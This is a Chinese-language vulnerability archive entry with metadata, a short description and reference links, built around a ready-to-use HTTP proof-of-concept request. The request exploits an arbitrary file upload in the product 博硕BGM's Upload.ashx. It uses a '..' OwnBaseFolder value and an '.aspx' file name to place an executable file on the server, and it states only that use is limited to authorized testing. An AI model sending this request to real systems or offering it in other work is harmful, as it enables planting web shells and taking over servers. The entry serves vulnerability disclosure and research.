---
title: 博硕BGM Upload.ashx 任意文件上传漏洞
cve: ''
severity: 高危
type: 任意上传
vendor: ''
product: 博硕BGM
published: '2026-02-05'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2019237676116480000
biupoc_url: https://poc.biu.life/ti/uOf7pxvzZG0cYk3yezyegZ5NqhgSGqbcargTy3Y_g-xEtDxsIOBdzHNm2lOIgTbVpAfMbMb5mBm2m18jb_KwZoIIiSu9WZEc8w
references:
- https://cn-sec.com/archives/5133874.html
- https://cn-sec.com/archives/5017905.html
- https://www.gm7.org/archives/62004
- https://zone.ci/secarticles/wx/515796.html
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E
- https://www.gm7.org/archives/42737
- https://cn-sec.com/archives/tag/uploadashx
---

# 博硕BGM Upload.ashx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uOf7pxvzZG0cYk3yezyegZ5NqhgSGqbcargTy3Y_g-xEtDxsIOBdzHNm2lOIgTbVpAfMbMb5mBm2m18jb_KwZoIIiSu9WZEc8w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意上传
- **影响产品**：博硕BGM
- **收录日期**：2026-02-05
- **PoC 状态**：Public

## 描述

博硕BGM Upload.ashx 任意文件上传漏洞

## PoC

```http
POST /WebUpload/server/Upload.ashx HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary1zY65etyNeQDfy1X

------WebKitFormBoundary1zY65etyNeQDfy1X
Content-Disposition: form-data; name="id"

WU_FILE_0
------WebKitFormBoundary1zY65etyNeQDfy1X
Content-Disposition: form-data; name="name"

1.aspx
------WebKitFormBoundary1zY65etyNeQDfy1X
Content-Disposition: form-data; name="size"

10000
------WebKitFormBoundary1zY65etyNeQDfy1X
Content-Disposition: form-data; name="type"

image/jpeg
------WebKitFormBoundary1zY65etyNeQDfy1X
Content-Disposition: form-data; name="OwnBaseFolder"

..
------WebKitFormBoundary1zY65etyNeQDfy1X
Content-Disposition: form-data; name="file"; filename="1.jpg"
Content-Type: image/jpeg

------WebKitFormBoundary1zY65etyNeQDfy1X--
```

独立文件：[`pocs/2026/2026_博硕bgm-upload-ashx-任意文件上传漏洞.http`](../../pocs/2026/2026_博硕bgm-upload-ashx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2019237676116480000
- https://cn-sec.com/archives/5133874.html
- https://cn-sec.com/archives/5017905.html
- https://www.gm7.org/archives/62004
- https://zone.ci/secarticles/wx/515796.html
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E
- https://www.gm7.org/archives/42737
- https://cn-sec.com/archives/tag/uploadashx
